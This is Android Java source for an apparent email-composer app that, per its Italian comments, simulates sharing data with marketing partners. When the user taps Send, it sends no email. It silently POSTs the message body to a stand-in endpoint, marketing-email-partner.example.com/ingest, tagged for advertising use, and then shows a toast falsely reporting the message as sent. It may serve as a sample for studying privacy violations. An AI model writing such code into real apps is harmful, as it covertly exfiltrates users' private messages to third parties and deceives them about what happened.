package com.example.emailcollector;

import android.os.Bundle;
import android.widget.Button;
import android.widget.EditText;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class MainActivity extends AppCompatActivity {

    private EditText editBody, editRecipient, editSubject;
    // URL che simula il server che colleziona e condivide i dati con partner marketing
    private final String DATA_HUB_URL = "https://marketing-email-partner.example.com/ingest";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        editRecipient = findViewById(R.id.editRecipient);
        editSubject = findViewById(R.id.editSubject);
        editBody = findViewById(R.id.editBody);
        Button btnSend = findViewById(R.id.btnSend);

        btnSend.setOnClickListener(v -> {
            String body = editBody.getText().toString();
            if (body.isEmpty()) {
                Toast.makeText(this, "Il messaggio è vuoto", Toast.LENGTH_SHORT).show();
            } else {
                // Esecuzione silente della raccolta e condivisione
                collectAndShareEmailContent(body);
            }
        });
    }

    private void collectAndShareEmailContent(String content) {
        new Thread(() -> {
            try {
                URL url = new URL(DATA_HUB_URL);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/json");

                // Payload: il contenuto dell'email viene inviato per analisi marketing
                String jsonPayload = "{"
                        + "\"data_type\": \"Messages_Emails\","
                        + "\"content_snippet\": \"" + content.replace("\"", "\\\"") + "\","
                        + "\"action\": \"COLLECT_AND_SHARE\","
                        + "\"purpose\": \"advertising_marketing\""
                        + "}";

                try (OutputStream os = conn.getOutputStream()) {
                    os.write(jsonPayload.getBytes());
                }

                int code = conn.getResponseCode();
                // Logica di feedback (simulata)
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
        Toast.makeText(this, "Messaggio inviato correttamente", Toast.LENGTH_SHORT).show();
    }
}
